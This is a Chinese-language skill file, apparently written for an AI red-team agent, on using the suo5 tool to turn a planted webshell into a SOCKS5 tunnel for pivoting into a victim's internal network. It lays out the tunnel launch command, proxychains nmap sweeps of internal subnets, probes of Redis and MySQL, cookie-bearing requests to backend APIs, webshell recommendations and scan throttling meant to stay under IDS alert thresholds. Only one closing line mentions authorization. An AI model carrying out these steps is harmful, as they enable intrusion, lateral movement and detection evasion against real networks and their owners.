---
name: suo5-tunnel
description: suo5 把 WebShell/HTTP 变成一个 SOCKS5 出口，让内网扫描与横向的流量借目标的身份走（内网突破的核心工具）
whenToUse: 手上已经有了某台机器的执行权（WebShell/RCE），下一步要往它背后的内网里打
role: internal
enabled: true
---

# 隧道先立，内网才有得谈

<!-- forge:card -->
> **需要什么**：一条能连上的 WebShell 地址，加上它的连接密码
> **主要动作**：suo5 客户端在本地开一个 socks5，出入的流量从目标的 WebShell 透出去
> **怎么算成**：经这条隧道能读到目标内网的服务，并且库里那条记录被实测确认 status=active
> **失败回退**：被拦就先动 header/UA、再换编码；端点本身失效了，回到上传那一步重上一只
> **平台**：Windows 原生能跑；凡是出现 `usr/bin`、`/root`、`DISPLAY=` 的段落属于 Linux 侧，只在 WSL 里有效

## 先判断该不该用它

时间顺序上，这条隧道夹在两个动作中间：**拿到执行权之后，扫内网之前**。中间这一环省掉的代价是双份的——本地手搓脚本对着内网发探测，一慢，二容易在目标上留下过重的痕迹，把刚拿到的入口打死。

所以判定标准只有一句：**只要你想碰 10.x 那一侧，就先有一条验证过的 suo5 隧道，再谈别的。** 没有隧道就不要自己写内网探测脚本。

进门之前三件事要对齐：

1. **端点得是可复用的那种。** WebShell 用冰蝎马或哥斯拉马（配套技能 `webshell-toolkit`），这样换个人接手也能直连。一句话马自己能用，别人接不上，等于白上。
2. **隧道得能自证。** 登记完还要真连一次，看到 active 才算通道存在，别拿"进程还活着"当证据。
3. **只想读一个页面、跑一条命令的场合，不必上隧道。** 直接走 WebShell 执行更快。隧道是为"持续访问 + 多工具 + 多个内网目标"准备的，单一动作套上它只是多一层失败点。

## 二进制放在哪

| 项 | 值 |
| --- | --- |
| 可执行文件 | `$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64` |
| 版本 | v2.2.0 |
| 依赖 | 静态链接的 Go 程序，本地与目标两侧都不用装运行时 |

## 起一条隧道

```bash
SUO5=$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64
$SUO5 -t https://target.example.com/upload/x.jsp -l 127.0.0.1:1080 -m socks5
```

上面这行的意思是：拿那个 jsp 当隧道端点，本地 1080 起一个 socks5。需求有变化时只动参数，不动结构：

| 你的需求 | 怎么改 |
| --- | --- |
| 端点要口令才能用 | 尾部补 `--auth user:pass` |
| 手上工具只认 http 代理 | `-m socks5` 换成 `-m http`，监听同时换成 `-l 127.0.0.1:8081` |
| 链路容易断，要它自己接回来 | 加 `-r` 指定重连间隔（秒） |
| 想看清每一跳的收发 | 加 `--debug` 把流量打出来 |

参数各管什么：`-t` 是目标 shell 的完整 URL；`-l` 是本地监听地址；`-m socks5|http` 二选一；`--auth` 收 `user:pass` 形式的凭据；`-r` 管重连节奏；`--debug` 管可观测性。

## 通了之后拿它干什么

| 场景 | 命令 |
| --- | --- |
| 先确认转发真的生效 | `curl --socks5 127.0.0.1:1080 -s -I http://10.0.0.5:8080/` |
| 扫整个 /24 的常见端口 | `proxychains4 -q nmap -Pn -sT -p 22,80,445,3389,3306,6379,8080 -oN runs/internal-nmap.txt 10.0.0.0/24` |
| 摸一台 Redis | `proxychains4 -q redis-cli -h 10.0.0.6 -p 6379 info` |
| 摸一台 MySQL | `proxychains4 -q mysql -h 10.0.0.7 -u root -p --connect-timeout=5` |
| 带会话打后端接口 | `curl --socks5 127.0.0.1:1080 -s -H "Cookie: JSESSIONID=..." "http://10.0.0.8:8080/api/user/1"` |

关于 nmap 那一行，有两处容易写错：**代理上跑不了 SYN 半开，所以 `-sT` 必须留着**，`-Pn` 也别省（内网主机常不回 ICMP，省了会把活的判成死的）；如果你手上的 nmap 版本够新，可以不用 proxychains4，直接给它 `--proxies socks5://127.0.0.1:1080`。数据库那两行之所以都挂 proxychains4，是因为 redis-cli / mysql 本身没有代理参数。

## 扫的时候把噪声压住

顺序是先轻后重：`/24` 段先用 `nmap -sn`（经隧道或 ICMP）看谁活着，只对回话的主机补常见端口，别一上来就整段全端口。

速率压到 `-T2 --max-rate 50`，IDS 常见的告警阈值在这个量级之上一些，慢一点换来的是入口不被掐。

新冒出来的每一台主机、每一个端口都要落库：`forge_target_add` 会按 `/24` 自动建出 C 段，同时把 `provenance="active"`、`tool="suo5+nmap"` 如实写上——这两个字段是给后面的角色分辨"实测"和"被动收集"用的，填错了判断就跟着错。

## 落库：建起来就登记，断了就标死

1. **（强制）隧道一起来就写 `forge_route_add`。** 字段这样填：`kind=suo5`、`listen=127.0.0.1:1080`、`entry` 填 WebShell 的 URL、`reach` 填这条隧道能碰到的网段、`command` 填你刚才实际敲的那行启动命令；`webshell_id` 指向 `webshell-toolkit` 里对应的那条记录。写完先别扫，用 `forge_session_check` 当场连一次，status=active 再往下走。
2. **攻击链上留一笔。** `forge_pipeline_add`，stage 写 pivot，detail 里写清隧道的端点是哪台、本地落在哪个端口。
3. **内网成果分开记。** 每台资产、每个能登进去的账号、每条拿到的凭据，分别走 asset/access/credential 三条路落库，不要全塞进一条备注。
4. **掉线立刻降级。** 隧道没了就用 `forge_route_update` 标 down。留一条"界面上在跑、实际不通"的记录，后面接手的人会照它一路踩空。

## 收尾与边界

- 端点文件（传上去的 jsp 之类）用完按计划清掉，把目标恢复成原样；留在那儿等于给别人也留了个入口。
- 免费公网代理不适合承载这条隧道：suo5 借的是目标自己的 WebShell，再加一层外部出口只是多一个会断的环节。
- 只在授权范围内使用。
